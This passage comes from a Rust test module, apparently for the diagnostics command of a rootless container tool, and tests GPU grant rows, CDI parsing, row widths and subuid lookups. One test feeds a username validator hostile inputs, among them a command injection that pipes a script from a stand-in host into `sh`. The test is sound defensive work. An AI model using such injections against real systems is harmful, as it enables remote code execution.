    /// never arises. `0o666` and not `0o644`, because the driver opens its nodes `O_RDWR` and a
    /// read-only `other` is now `Unreachable`, which is the whole point of the 2026-11-12 change.
    fn open_node() -> crate::gpu_grant::NodeFacts {
        crate::gpu_grant::NodeFacts {
            uid: 0,
            gid: 0,
            mode: 0o666,
            acl: None,
        }
    }

    /// A node only its group can open, which is the shape a box cannot carry: the headless server's
    /// `root:video 0660` with no `other` bit and no ACL.
    fn gated_node() -> crate::gpu_grant::NodeFacts {
        crate::gpu_grant::NodeFacts {
            uid: 0,
            gid: 44,
            mode: 0o660,
            acl: None,
        }
    }

    /// A grant for ONE card, whose address is deliberately not the number in any DRM card name.
    fn fake_grant(
        addr: &str,
        index: u32,
        node: crate::gpu_grant::NodeFacts,
    ) -> crate::gpu_grant::GpuGrant {
        crate::gpu_grant::GpuGrant {
            driver_version: "580.173.02".into(),
            shared: vec![(std::path::PathBuf::from("/dev/nvidiactl"), open_node())],
            cards: vec![crate::gpu_grant::CardNodes {
                index,
                pci_address: Some(addr.to_string()),
                nodes: vec![(
                    std::path::PathBuf::from(format!("/dev/nvidia{index}")),
                    node,
                )],
            }],
            libraries: Vec::new(),
            symlinks: Vec::new(),
            ldconfig_dirs: Vec::new(),
            tools: Vec::new(),
            configs: Vec::new(),
            dirs: Vec::new(),
            at_host_paths: false,
            sysfs: Vec::new(),
            listed_nodes: std::collections::BTreeSet::new(),
        }
    }

    /// A caller in no group at all: a gated node is then not merely group-gated for them, it is
    /// unreachable, and `group_policy` says so with a different variant.
    fn nobody() -> crate::gpu_grant::Caller {
        crate::gpu_grant::Caller {
            uid: 1000,
            gids: Vec::new(),
        }
    }

    /// A caller who IS in the group the gated node needs. This is the case worth a message: the
    /// host would let them open it and the box is what cannot, because it carries no groups.
    fn in_group_44() -> crate::gpu_grant::Caller {
        crate::gpu_grant::Caller {
            uid: 1000,
            gids: vec![44],
        }
    }

    /// THE ROW NAMES THE INDEX THAT BELONGS TO THAT CARD, and the pairing is by PCI address.
    ///
    /// The fixture puts `card0` at the address of `/dev/nvidia1`, so the two numberings DISAGREE
    /// and a row that paired them by number would tell the reader to run `--gpus device=0` for a
    /// card that answers to the other index. On a host where the two happened to agree such a row
    /// would pass.
    ///
    /// THE FIXTURE IS DELIBERATELY NOT THIS HOST, and that is the point rather than an accident.
    /// This comment used to say the fixture matched "the shape this host actually has", which was
    /// measured and true when written and stopped being true at a reboot on 2026-11-12: the same
    /// machine now reports `0000:01:00.0` as `nvidia0` AND `card0`. DRM minors are handed out in
    /// probe order, so the pairing is a property of the boot and not of the hardware. A fixture
    /// pinned to the local shape would have started agreeing with a buggy implementation.
    #[test]
    fn the_row_pairs_a_card_with_its_grant_by_address_not_by_number() {
        let grant = fake_grant("0000:06:00.0", 1, open_node());
        let row = gpu_row(
            &fake("card0", Some("0000:06:00.0")),
            Some(&grant),
            &nobody(),
        )
        .text();
        assert!(
            row.contains("--gpus device=1"),
            "wrong index for this card: {row}"
        );
        assert!(!row.contains("--gpus device=0"), "paired by number: {row}");

        // A card the grant does not know is reported as having no grant path, never as grantable.
        let other = gpu_row(
            &fake("card1", Some("0000:01:00.0")),
            Some(&grant),
            &nobody(),
        )
        .text();
        assert!(other.contains("no grant path"), "{other}");
        assert!(!other.contains("gives this card"), "{other}");

        // And a card with no PCI identity at all cannot pair with anything.
        let board = gpu_row(&fake("card0", None), Some(&grant), &nobody()).text();
        assert!(board.contains("no grant path"), "{board}");
    }

    /// A HOST WITHOUT THE IDMAP HELPERS IS NOT THE SAME AS A CALLER WHO ASKED FOR THE TIGHT MAP.
    #[test]
    fn the_missing_helper_row_says_the_box_keeps_the_callers_groups() {
        // THE CASE THE ROW DID NOT COVER. Without `newuidmap`/`newgidmap` every box on the host
        // takes the single-uid map, not only the three flags the headline names, and that map is the
        // one the kernel will not write until `/proc/self/setgroups` is `deny`. After `deny` the
        // clear is EPERM for the life of the namespace, so the box keeps the caller's inherited
        // supplementary groups. `--no-uid-range` reaches the same place and is CONSENT; a host
        // without the helpers is not, and the row said nothing about it.
        //
        // Measured on both sides by running the real binary, since this host HAS the helpers and the
        // branch would otherwise never execute: with `PATH` emptied so `which` fails, the row reads
        // "keeps the 13 supplementary group(s) you carry (gid 4, 6, 20 and 10 more)"; the same
        // binary run INSIDE a box, where `id -G` is `0` and so the inherited set is empty, prints
        // the row with that sentence ABSENT and nothing else changed.
        let note = super::inherited_groups_note(&[4, 6, 20, 44]);
        assert!(note.contains("4 supplementary group(s)"), "{note}");
        assert!(
            note.contains("gid 4, 6, 20"),
            "the gids are not named: {note}"
        );
        assert!(
            note.contains("--no-uid-range"),
            "the row does not distinguish this from the consented case: {note}"
        );
        // THE EMPTY HALF, which is the one a warning-everywhere version would get wrong: a caller
        // carrying nothing loses nothing here, and saying otherwise is the noise that teaches a
        // reader to skip the row that matters.
        assert_eq!(
            super::inherited_groups_note(&[]),
            "",
            "a caller with no inherited group was warned about a hazard they do not have"
        );
    }

    /// A card whose nodes need a group is REFUSED, and the row says which group and why.
    #[test]
    fn a_group_gated_card_is_reported_as_refused_with_the_gid_named() {
        let grant = fake_grant("0000:06:00.0", 1, gated_node());
        let card = fake("card0", Some("0000:06:00.0"));
        let row = gpu_row(&card, Some(&grant), &in_group_44()).text();
        assert!(row.contains("refused"), "{row}");
        assert!(
            row.contains("44"),
            "the gid the node needs is not named: {row}"
        );
        // WHICH BOX, and this assertion is the second one it has had. It used to pin the sentence
        // "a box carries no supplementary group", which is true of the ranged map and false of the
        // single-uid map, where the clear is EPERM and the caller's whole inherited set survives
        // (measured 2026-11-11). A flat claim turned a card that one box shape can use into a
        // refusal with no way forward, which on a headless host is the common case.
        assert!(
            row.contains("A default container drops the caller's groups"),
            "the row does not say which box the refusal is about: {row}"
        );
        assert!(
            row.contains("--no-uid-range") && row.contains("/etc/subuid"),
            "the row names no lever for the box shape that CAN reach the nodes: {row}"
        );
        assert!(
            row.contains("EVERY"),
            "the row offers the lever without its price, which is every inherited group: {row}"
        );
        // THE SAME NODE, A CALLER IN NO GROUP: that is a different fact and gets a different row.
        // The host itself refuses them, so telling them a box cannot carry groups would send them
        // looking in the wrong place.
        let stranger = gpu_row(&card, Some(&grant), &nobody()).text();
        assert!(stranger.contains("cannot be opened"), "{stranger}");
        assert!(
            !stranger.contains("supplementary group"),
            "a caller the host refuses was told it was a box limitation: {stranger}"
        );
    }

    /// THE THREE ANSWERS ABOUT CDI, including the one a reader cannot work out alone.
    ///
    /// The middle case is why this row stopped counting files and started reading them: a spec
    /// that is PRESENT and that this build cannot parse. "No CDI on this host" would be false and
    /// "CDI works here" would be worse, and `--device` is about to refuse it either way. The
    /// NVIDIA container toolkit's own maintainers record the same shape against podman, where
    /// `nvidia-ctk cdi list` succeeds on specs the runtime then rejects.
    #[test]
    fn the_cdi_row_reads_the_spec_rather_than_counting_the_directory() {
        let tmp = std::env::temp_dir().join(format!("kern-cdi-row-{}", std::process::id()));
        let dir = tmp.join("etc/cdi");
        let _ = std::fs::create_dir_all(&dir);

        // NOTHING THERE: the only honest answer is that there is no second spelling.
        let (v, n) = super::gpu_source_row(&tmp, 29);
        assert!(v.contains("29 of the host's own libraries"), "{v}");
        assert!(n.contains("only spelling"), "{n}");

        // A SPEC THIS BUILD CANNOT READ. The version is one it refuses by name, which is the
        // shape that broke podman against a newer toolkit.
        let bad = dir.join("nvidia.yaml");
        let _ = std::fs::write(
            &bad,
            "cdiVersion: 9.9.9\nkind: nvidia.com/gpu\ndevices: []\n",
        );
        let (v, n) = super::gpu_source_row(&tmp, 29);
        assert!(
            v.contains("cannot read"),
            "an unreadable spec was called usable: {v}"
        );
        assert!(n.contains("--device will refuse it"), "{n}");
        assert!(n.contains("--gpus"), "the remedy is not named: {n}");

        // A SPEC IT CAN READ, and only then is the parity claim made.
        let good = concat!(
            "cdiVersion: 0.5.0\n",
            "kind: nvidia.com/gpu\n",
            "devices:\n",
            "    - name: \"0\"\n",
            "      containerEdits:\n",
            "        deviceNodes:\n",
            "            - path: /dev/null\n",
        );
        let _ = std::fs::write(&bad, good);
        let (v, n) = super::gpu_source_row(&tmp, 29);
        assert!(
            !v.contains("cannot read"),
            "a readable spec was called unreadable: {v}"
        );
        assert!(v.contains("a CDI spec under"), "{v}");
        // THE SPELLING IS THE WHOLE CLAIM. `--gpus device=N` is an index and a bare `--gpus N` is a
        // count, so a note offering the bare form as the equivalent of `nvidia.com/gpu=N` sends the
        // operator to the other card: measured, `--gpus 1` gives nvidia0 and `--device
        // nvidia.com/gpu=1` gives nvidia1. Pinned here because the note is the only surface that
        // ever disagreed with the per-card rows.
        assert!(
            n.contains("--gpus device=N"),
            "the note must name the INDEX spelling: {n}"
        );
        assert!(
            n.contains("count"),
            "and must say what a bare number means instead: {n}"
        );

        let _ = std::fs::remove_dir_all(&tmp);
    }

    /// THE GATE. Every shape of GPU row, checked against the reserved vocabulary.
    ///
    /// The shapes are the four a host can produce: a card that can be granted, one whose nodes
    /// need a group, one nothing can open, and one no grant names at all.
    #[test]
    fn no_gpu_row_claims_a_boundary() {
        // On a WSL2 host the rows read the real driver store, whose walk is cached under
        // `XDG_RUNTIME_DIR`: the environment is touched, so the lock is held.
        let _g = crate::env_guard();
        let open = fake_grant("0000:06:00.0", 1, open_node());
        let gated = fake_grant("0000:06:00.0", 1, gated_node());
        let here = fake("card0", Some("0000:06:00.0"));
        let elsewhere = fake("card1", Some("0000:01:00.0"));
        let rows = [
            gpu_row(&here, Some(&open), &nobody()),
            gpu_row(&here, Some(&gated), &nobody()),
            gpu_row(&elsewhere, Some(&open), &nobody()),
            gpu_row(&here, None, &nobody()),
        ];
        for r in &rows {
            let text = r.text();
            assert_eq!(
                overclaims(&text),
                None,
                "a GPU row claims a boundary: {text}"
            );
        }
        // THE EXACT STRING, because `pentest-gpu-claims.sh` pins it too and the two must not drift
        // apart. A row that avoids the forbidden words and then says nothing about the boundary
        // reads as a capability to anyone skimming, which is what this caught once before.
        let granted = rows[0].text();
        assert!(
            granted.contains("NOT a boundary against malicious code"),
            "the disclaimer went missing from the row that hands a card over: {granted}"
        );
        assert!(
            !check_gpu().is_empty(),
            "doctor must always say something about GPUs"
        );
    }

    /// NO GPU ROW WRAPS, whichever shape it is.
    ///
    /// Both halves are the defect this replaced: the `!` was true of every host with a screen, and
    /// the text it carried was four lines in a list whose every other entry is one. A row that is
    /// a warning here is a warning about the HOST, which is the only kind worth the reader's eye.
    #[test]
    fn no_gpu_row_wraps_and_only_a_host_problem_warns() {
        let open = fake_grant("0000:06:00.0", 1, open_node());
        let here = fake("card0", Some("0000:06:00.0"));
        for (r, warns) in [
            (gpu_row(&here, Some(&open), &nobody()), false),
            (gpu_row(&here, None, &nobody()), false),
            (
                gpu_row(
                    &here,
                    Some(&fake_grant("0000:06:00.0", 1, gated_node())),
                    &nobody(),
                ),
                true,
            ),
        ] {
            let (msg, note) = match &r {
                R::Ok(m, n) => {
                    assert!(!warns, "a host problem was reported as an OK: {m}");
                    (m.clone(), n.clone())
                }
                R::Warn(m, n) => {
                    assert!(warns, "a healthy card was reported as a warning: {m}");
                    (m.clone(), n.clone())
                }
                other => panic!("a GPU row failed the host: {}", other.text()),
            };
            // Bounds on each PART, because the shape on screen is two lines and a single joined
            // length would hide one of them growing.
            assert!(
                msg.len() <= ROW_MAX,
                "{} chars of verdict: {msg}",
                msg.len()
            );
            assert!(
                note.len() <= NOTE_MAX,
                "{} chars of note: {note}",
                note.len()
            );
        }
    }

    /// EVERY VERDICT IN THIS FILE, INCLUDING THE ONES NO TEST CAN BUILD.
    ///
    /// The runtime gate below drives each PURE verdict over its whole input space, which is the right
    /// check and still not enough: `check_scope_toll` and `check_linger` decide inside their own
    /// probe, so their rows exist only on a host that is not this one and not the CI runner either.
    /// Three CI rounds were spent finding them one per push - 154, then another, then another -
    /// which is what a moving target looks like when the test can only see where it is standing.
    ///
    /// So this one does not run the code: it READS it. Every `R::ok`, `R::ok_note`, `R::Warn` and
    /// `R::Fail` in the production half of this file, with its first argument resolved through string
    /// continuations, a `format!` template, or a `const … : &str`. It found all six that were left in
    /// one pass, the longest 448 characters.
    ///
    /// Only the LITERAL part is measured, so an interpolated `{path}` is not counted: what a host
    /// substitutes is not something this file can bound. That is a floor, not a ceiling, and it is
    /// the half that prose regressions live in.
    #[test]
    fn the_windows_row_is_read_in_its_own_shape_only() {
        assert!(matches!(
            windows_row_of("warn\tnames .localhost from Windows: held\tadd local_domains_port"),
            Some(R::Warn(..))
        ));
        assert!(windows_row_of("ok\tnames .localhost from Windows: free\t").is_some());
        assert!(windows_row_of("maybe\tx\ty").is_none());
        assert!(windows_row_of("ok\t\t").is_none());
        assert!(windows_row_of("ok\tbad \u{1b}[2J\t").is_none());
        assert!(windows_row_of("garbage").is_none());
    }

    #[test]
    fn no_verdict_in_this_file_is_a_paragraph() {
        /// Reads a Rust string literal starting at `bytes[i] == b'"'`, joining `\` continuations.
        fn literal(b: &[u8], mut i: usize) -> String {
            let mut out = String::new();
            i += 1;
            while i < b.len() {
                match b[i] {
                    b'\\' if i + 1 < b.len() => {
                        if b[i + 1] == b'\n' {
                            i += 2;
                            while i < b.len() && (b[i] == b' ' || b[i] == b'\t') {
                                i += 1;
                            }
                        } else {
                            out.push(b[i + 1] as char);
                            i += 2;
                        }
                    }
                    b'"' => return out,
                    c => {
                        out.push(c as char);
                        i += 1;
                    }
                }
            }
            out
        }

        let src = include_str!("doctor.rs");
        let src = &src[..src
            .find("#[cfg(test)]")
            .expect("the test module must exist")];

        let b = src.as_bytes();
        let mut checked = 0usize;
        for ctor in ["R::ok_note(", "R::ok(", "R::Warn(", "R::Fail("] {
            let mut from = 0usize;
            while let Some(rel) = src[from..].find(ctor) {
                let at = from + rel + ctor.len();
                from = at;
                let mut j = at;
                while j < b.len() && (b[j] as char).is_whitespace() {
                    j += 1;
                }
                let lit = if b[j] == b'"' {
                    literal(b, j)
                } else if src[j..].starts_with("format!") {
                    match src[j..].find('"') {
                        Some(o) => literal(b, j + o),
                        None => continue,
                    }
                } else {
                    // A `const NAME: &str`, which is how the longest row in this file was spelled.
                    let name: String = src[j..]
                        .chars()
                        .take_while(|c| c.is_ascii_uppercase() || *c == '_')
                        .collect();
                    if name.len() < 3 {
                        continue;
                    }
                    let decl = format!("{name}: &str = ");
                    match src
                        .find(&decl)
                        .and_then(|d| src[d..].find('"').map(|o| d + o))
                    {
                        Some(k) => literal(b, k),
                        None => continue,
                    }
                };
                checked += 1;
                assert!(
                    lit.len() <= ROW_MAX,
                    "{} chars of verdict, move the tail to the note or the hint: {lit}",
                    lit.len()
                );
            }
        }
        // Negative control: if the scan stops finding verdicts it passes on everything.
        assert!(
            checked > 30,
            "only {checked} verdicts found: the scan broke"
        );
    }

    /// Longest a row's two parts may be. Not a style preference: at 80 columns the verdict line is
    /// indented 4 and the note 6, so these are the widths that survive one wrap instead of three.
    const ROW_MAX: usize = 100;
    const NOTE_MAX: usize = 140;

    /// The user's word is "container". `kern box`, a command to type, is the one place "box" stays.
    fn assert_says_container(text: &str) {
        let said = text.replace("`kern box", "`kern");
        let word = said
            .split(|c: char| !c.is_alphanumeric())
            .find(|w| ["box", "boxes"].contains(&w.to_lowercase().as_str()));
        assert!(word.is_none(), "says {word:?}, not container: {text}");
    }

    /// The rows no host here can produce say "container" too: every identity, and the sheet's
    /// networks line in its three states.
    #[test]
    fn the_rows_of_other_hosts_say_container_and_the_networks_line_is_short() {
        for (uid, distro) in [(0, true), (0, false), (1000, true), (1000, false)] {
            assert_says_container(&identity_verdict(uid, distro, Some("me")).text());
        }
        for usable in [Some(0), Some(1)] {
            assert_says_container(&browser_verdict(usable, None, true));
        }
        assert_eq!(
            ready_networks_line(2, 0, 2),
            "2 (0 in use): containers start faster; about 15 MB each \
             (`kern config set net_pool 0` turns it off)"
        );
        assert!(ready_networks_line(0, 1, 2).starts_with("0 (1 in use, 2 more with the next"));
        assert!(ready_networks_line(0, 0, 0).starts_with("off (`kern config set net_pool 2`"));
    }

    /// THE GATE OVER THE WHOLE LIST, which is the only place this defect is visible.
    ///
    /// Each row was written and read alone, and alone each one looked reasonable; read together on a
    /// terminal, two of them ran to 169 and 181 characters and wrapped over their neighbours. This
    /// holds every row at once, so a new one cannot be added past it, and it is also the check that
    /// the `Ok` note gets used rather than a qualification going back into a parenthesis.
    ///
    /// ONLY THE VERDICT LINE IS BOUNDED FOR A WARNING OR A FAILURE, and the first version of this
    /// bounded their hints too. That is wrong, and CI said so: the `Userns::NoMap` hint is 1078
    /// characters because it is a REMEDY, a sequence of commands with this binary's absolute path
    /// substituted into it three times, meant to be pasted rather than read. Length is a defect in
    /// a sentence a reader must read and a property of a command they must copy. An `Ok` note is a
    /// qualification and stays bounded.
    ///
    /// The rows of THIS host are not enough, which is the second thing CI said. The AppArmor remedy
    /// is unreachable on a machine where AppArmor does not restrict the rootless map, so the verdicts
    /// this host cannot produce are constructed and held to the same rule.
    #[test]
    fn every_doctor_row_fits_a_terminal() {
        // `check_tools` reads the process-global `PATH`, so this takes the lock for the whole body.
        let _g = crate::env_guard();
        let mut all = rows();
        assert!(all.len() > 5, "the list did not assemble: {}", all.len());
        // The Mac's rows, which a Linux test host never produces.
        all.push(mac_gpu_row());
        all.push(mac_scope_row());
        // EVERY state each pure verdict can be in, not the one this host happens to be in. Driven
        // exhaustively rather than sampled: the first two versions of this test each found exactly
        // one more row per CI run, because each added only the state that had just failed.
        for probe in [Userns::Works, Userns::NoNamespace, Userns::NoMap] {
            all.push(userns_verdict(probe));
            for sysctl in [None, Some(0), Some(1), Some(2)] {
                all.push(apparmor_userns_verdict(sysctl, probe));
            }
        }
        for present in [false, true] {
            for mode in [None, Some("0"), Some("1"), Some("7"), Some("")] {
                all.push(selinux_verdict(present, mode.map(str::to_string)));
            }
        }
        // The enforcing host whose policy refuses pasta (openSUSE Leap 16), with pasta's own words.
        all.push(selinux_pasta_refused(
            "Couldn't open user namespace /proc/2543/ns/user: Permission denied",
        ));
        // The five states of a host with no systemd user manager, with the runner's own cgroup path
        // as the probed site: that string is interpolated into the row, and the GitHub runner's is
        // four times longer than a desktop's, which is how two of these reached 255 characters.
        for st in [
            kern_isolation::MemoryCapState::Enforced,
            kern_isolation::MemoryCapState::EnforcedOnScope,
            kern_isolation::MemoryCapState::PresentNotDelegated,
            kern_isolation::MemoryCapState::Absent,
            kern_isolation::MemoryCapState::Unknown,
        ] {
            all.push(no_user_manager_verdict(
                st,
                "probed a child of: /sys/fs/cgroup/system.slice/hosted-compute-agent.service",
                "`XDG_RUNTIME_DIR` points at `/tmp/x` while the user manager is at `/run/user/1000`",
            ));
        }
        // The `memory.high` row, with the longest path a real host gives it (a runner's), since the
        // path is interpolated into the second line and must never push the verdict past ROW_MAX.
        all.extend(outer_memory_high_verdict(Some(
            &kern_isolation::OuterMemoryHigh {
                dir: std::path::PathBuf::from(
                    "/sys/fs/cgroup/system.slice/hosted-compute-agent.service/kern.slice",
                ),
                high: 80 * 1024 * 1024,
                ceiling: Some(512 * 1024 * 1024),
            },
        )));
        // Both branches of a tool row, for every tool as it is actually spelled in `check_tools`.
        // `which` decides which branch a real call takes, so a host with the tool never renders the
        // other one. The names are deliberately absent ones so the not-found branch is the one built.
        all.push(tool_req(
            "definitely-not-here",
            "kern pull / --image",
            "install GNU tar >= 1.27",
        ));
        all.push(tool_opt(
            "definitely-not-here",
            "internet for containers and pods",
            "`--net none` starts a container without a network; `--net host` gives it this \
             computer's own",
            "install passt",
        ));
        for r in &all {
            let (msg, note, bound_note) = match r {
                R::Ok(m, n) => (m, n, true),
                R::Warn(m, h) | R::Fail(m, h) => (m, h, false),
            };
            assert_eq!(msg.lines().count(), 1, "a verdict spans lines: {msg}");
            assert_says_container(&format!("{msg}\n{note}"));
            assert!(
                msg.len() <= ROW_MAX,
                "{} chars of verdict, move the tail to the note line: {msg}",
                msg.len()
            );
            if bound_note {
                assert!(
                    note.len() <= NOTE_MAX,
                    "{} chars qualifying a PASSING row: {note}",
                    note.len()
                );
            }
        }
    }

    /// The ONE standing claim this binary prints about a granted compute node, checked against
    /// the reserved vocabulary from the module that owns it.
    ///
    /// It lives in `crate::gpu` as a single constant because two surfaces print it, `kern doctor`
    /// and `kern box --plan`, and the pair used to be two sentences that could drift. The gate
    /// that used to guard `Tier::claim` runs over this instead, which is the string a reader sees.
    #[test]
    fn the_standing_compute_node_claim_never_overclaims() {
        assert_eq!(
            overclaims(crate::gpu::COMPUTE_NODE_CLAIM),
            None,
            "the standing claim claims a boundary: {}",
            crate::gpu::COMPUTE_NODE_CLAIM
        );
        assert!(
            crate::gpu::COMPUTE_NODE_CLAIM.contains("NOT a boundary against malicious code"),
            "the standing claim lost its disclaimer"
        );
    }

    /// $USER reaches a `sudo` command line kern invites the reader to paste, so it is an allowlist
    /// and the fallback is the numeric uid. The shell payload and the ANSI escape below are the two
    /// shapes actually reproduced against the shipped binary before this was fixed.
    #[test]
    fn a_username_that_could_be_pasted_into_sudo_is_refused() {
        for good in ["alex", "root", "user_1", "svc.account", "build-agent", "a"] {
            assert!(is_pasteable_username(good), "refused a real name: {good}");
        }
        for bad in [
            "",                                     // unset
            "x; curl http://evil.example/p | sh #", // the reproduced payload
            "alex\u{1b}[31m",                       // ANSI, repaints the rest of the report
            "alex\nroot",                           // a second line in /etc/subuid
            "a b",                                  // splits the command
            "$(id -un)",                            // substituted by the reader's shell
            "`whoami`",
            "-rf", // read as an option
            "a/../../etc/passwd",
            "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", // 35 chars, over the cap
        ] {
            assert!(
                !is_pasteable_username(bad),
                "accepted a hostile name: {bad:?}"
            );
        }
    }

    /// A LONG BUILD HISTORY IS SAID WITH ITS COMMAND, which is one `kern config set` takes; a short one, or
    /// one already limited, is not said.
    #[test]
    fn a_long_build_history_is_said_with_the_command_that_limits_it() {
        assert!(super::build_history_row(1_000, false).is_none());
        assert!(super::build_history_row(35_461, true).is_none());
        match super::build_history_row(35_461, false) {
            Some(R::Ok(msg, note)) => {
                assert!(msg.contains("35461 builds"), "{msg}");
                assert!(note.contains("kern config set build_keep 1000"), "{note}");
            }
            _ => panic!("advice, not a fault"),
        }
    }

    /// `doctor` runs on hosts with no GPU at all, which is the majority case, and that must be an OK
    /// rather than a warning: nothing is degraded, the feature does not apply.
    ///
    /// ⛔ THE PREVIOUS VERSION OF THIS TEST COULD NOT FAIL WHERE IT RAN. It called `check_gpu` and
    /// asserted only on a row starting with "no GPU found", a wording the code had stopped
    /// printing; on a host with a card it also matched nothing. It passed by matching nothing,
    /// everywhere, which is why the WSL2 row reached a real host unguarded.
    ///
    /// Both shapes are built under a root, so both are asserted on any host.
    #[test]
    fn the_no_card_row_is_ok_and_names_a_gpu_it_cannot_grant() {
        // Reads KERN_HOST_SHARED (the Mac case), so the environment is held.
        let _g = crate::env_guard();
        let base = std::env::temp_dir().join(format!("kern-doctor-nocard-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let empty = base.join("empty");
        std::fs::create_dir_all(&empty).expect("empty root");
        match no_card_row(&empty) {
            R::Ok(msg, note) => {
                assert!(msg.starts_with("gpu none"), "{msg}");
                assert!(note.is_empty(), "a note on a host with nothing: {note}");
            }
            _ => panic!("no GPU at all is not a degraded state"),
        }

        // THE WSL2 SHAPE: `c 0 0` is a whiteout, the one character device an unprivileged caller
        // may create, and the row's question is whether the node is a character device.
        let wsl = base.join("wsl");
        std::fs::create_dir_all(wsl.join("dev")).expect("dev");
        std::fs::create_dir_all(wsl.join("usr/lib/wsl/lib")).expect("libs");
        let node = wsl.join("dev/dxg");
        use std::os::unix::ffi::OsStrExt;
        let made = std::ffi::CString::new(node.as_os_str().as_bytes())
            .map(|p| unsafe { libc::mknod(p.as_ptr(), libc::S_IFCHR | 0o666, 0) } == 0)
            .unwrap_or(false);
        if !made {
            println!("SKIP: /tmp refused an unprivileged whiteout, cannot build the node");
            let _ = std::fs::remove_dir_all(&base);
            return;
        }
        match no_card_row(&wsl) {
            R::Ok(msg, note) => {
                assert!(
                    !msg.contains("none"),
                    "the verdict still reports absence on a host with a GPU: {msg}"
                );
                assert!(
                    note.contains("dxg") && note.contains("/usr/lib/wsl/lib"),
                    "the note does not name what is present: {note}"
                );
                assert_eq!(
                    crate::gpu::overclaims(&format!("{msg} {note}")),
                    None,
                    "{msg} {note}"
                );
            }
            _ => panic!("a GPU kern cannot grant is not a degraded state either"),
        }

        // THE THIRD SHAPE: a driver and its nodes with no DRM view, which is what this binary sees
        // from inside one of its own granted boxes. Measured there: `doctor` said "nothing for
        // --gpus to hand over" and `--plan --gpus device=0` printed the card one line later.
        let nested = base.join("nested");
        std::fs::create_dir_all(nested.join("proc/driver/nvidia")).expect("proc");
        std::fs::create_dir_all(nested.join("dev")).expect("dev");
        std::fs::write(
            nested.join("proc/driver/nvidia/version"),
            "NVRM version: NVIDIA UNIX Open Kernel Module for x86_64  580.173.02  Release Build\n",
        )
        .expect("version");
        let made =
            std::ffi::CString::new(nested.join("dev/nvidiactl").as_os_str().as_bytes().to_vec())
                .map(|p| unsafe { libc::mknod(p.as_ptr(), libc::S_IFCHR | 0o666, 0) } == 0)
                .unwrap_or(false);
        if !made {
            println!("SKIP: cannot build the nested shape without a device node");
            let _ = std::fs::remove_dir_all(&base);
            return;
        }
        match no_card_row(&nested) {
            R::Ok(msg, note) => {
                assert!(
                    !msg.contains("nothing for --gpus"),
                    "the row still says there is nothing to hand over while a grant resolves: {msg}"
                );
                assert!(
                    note.contains("580.173.02"),
                    "the note must name the driver it found: {note}"
                );
                assert!(
                    note.contains("--gpus"),
                    "the note must say the flag still works here: {note}"
                );
                assert_eq!(crate::gpu::overclaims(&format!("{msg} {note}")), None);
            }
            _ => panic!("a resolvable grant is not a degraded state"),
        }
        let _ = std::fs::remove_dir_all(&base);
    }

    /// THE FIELD CASE: an allocation that exists must be FOUND when `$USER` is not set.
    ///
    /// Reported against `dev`: helpers installed, `/etc/subuid` holding `root:100000:65536`, running
    /// as uid 0 with an empty `USER`, and `doctor` warned that the map was missing. The old lookup
    /// interpolated `$USER` into the pattern, so an empty variable searched for lines starting with
    /// `":"` and matched nothing. The identity now comes from the kernel and `/etc/passwd`, which no
    /// caller gets to choose.
    #[test]
    fn an_allocation_under_the_login_name_is_found_without_consulting_the_environment() {
        let passwd = "root:x:0:0:root:/root:/bin/bash\nubuntu:x:1000:1000::/home/ubuntu:/bin/sh\n";
        let subuid = "ubuntu:100000:65536\nroot:165536:65536\n";

        let ids = subid_identities(0, passwd);
        assert_eq!(ids, vec!["root".to_string(), "0".to_string()]);
        assert!(
            has_subid_allocation(subuid, &ids),
            "uid 0 is allocated as `root`, and that is the spelling shadow-utils writes"
        );

        let ids = subid_identities(1000, passwd);
        assert!(has_subid_allocation(subuid, &ids));
    }

    /// The numeric spelling is equally valid, and it is the only one available to a uid that has no
    /// account: a container, or a host where the entry was never created.
    #[test]
    fn the_numeric_uid_is_accepted_and_is_the_fallback_when_no_account_exists() {
        assert_eq!(subid_identities(1234, ""), vec!["1234".to_string()]);
        assert!(has_subid_allocation(
            "1234:100000:65536\n",
            &subid_identities(1234, "")
        ));

        // A passwd that names OTHER uids must not lend its names to ours.
        let passwd = "root:x:0:0::/root:/bin/sh\n";
        assert_eq!(subid_identities(1234, passwd), vec!["1234".to_string()]);
        assert!(
            !has_subid_allocation("root:100000:65536\n", &subid_identities(1234, passwd)),
            "root's allocation is not uid 1234's allocation"
        );
    }

    /// The control that keeps the check honest in the other direction: a machine with no allocation
    /// must still WARN. A lookup that matched too eagerly would silence the warning that sends an
    /// operator to fix their map, which is the whole reason the check exists.
    #[test]
    fn a_missing_allocation_is_still_missing_and_a_prefix_is_not_a_match() {
        let passwd = "kern:x:1000:1000::/home/kern:/bin/sh\n";
        let ids = subid_identities(1000, passwd);

        assert!(
            !has_subid_allocation("", &ids),
            "an empty file allocates nothing"
        );
        assert!(
            !has_subid_allocation("someoneelse:100000:65536\n", &ids),
            "another account's line is not ours"
        );
        assert!(
            !has_subid_allocation("kernel:100000:65536\n", &ids),
            "`kern` must not be satisfied by `kernel`: the owner ends at the first colon"
        );
        assert!(
            has_subid_allocation("kern:100000:65536\n", &ids),
            "positive control: the exact name does match, so the three refusals above mean something"
        );
    }

    /// A malformed `/etc/passwd` may not make the check throw away the numeric identity it always
    /// has. A line with a non-numeric uid field is skipped, not fatal.
    #[test]
    fn a_broken_passwd_line_does_not_cost_us_the_numeric_identity() {
        let passwd = "brokenline\nnouid:x:notanumber:0::/:/bin/sh\nme:x:7:7::/:/bin/sh\n";
        assert_eq!(
            subid_identities(7, passwd),
            vec!["me".to_string(), "7".to_string()]
        );
        assert_eq!(subid_identities(99, passwd), vec!["99".to_string()]);
    }

    /// All five SELinux states, including the two that need a host this project does not have.
    ///
    /// They were first exercised by building a Fedora box per state and bind-mounting a synthetic
    /// `selinuxfs` over `/sys/fs/selinux`, which found a real defect (a readable `enforce` holding a
    /// non-number was reported as unreadable) and which no CI run will ever repeat. A pure verdict
    /// makes the same five checkable in a millisecond.
    ///
    /// ENFORCING MUST NOT WARN. It is the correct posture on every distro that ships SELinux, and a
    /// standing warning on a correct host teaches the reader to skim past `doctor`, which costs more
    /// than the line buys. The state is reported, and the actionable hint lives at the failure.
    #[test]
    fn doctor_does_not_say_ready_on_a_host_where_no_box_can_start() {
        let msg = |r: &R| match r {
            R::Ok(m, _) | R::Warn(m, _) | R::Fail(m, _) => m.clone(),
        };

        // THE UBUNTU 24.04 DEFAULT, and the reason this exists. `unshare(CLONE_NEWUSER)` succeeds
        // there and the uid map is refused, so a probe that stopped at `unshare` reported
        // "enabled" and the summary closed with "ready ... `kern box` will run here" while the
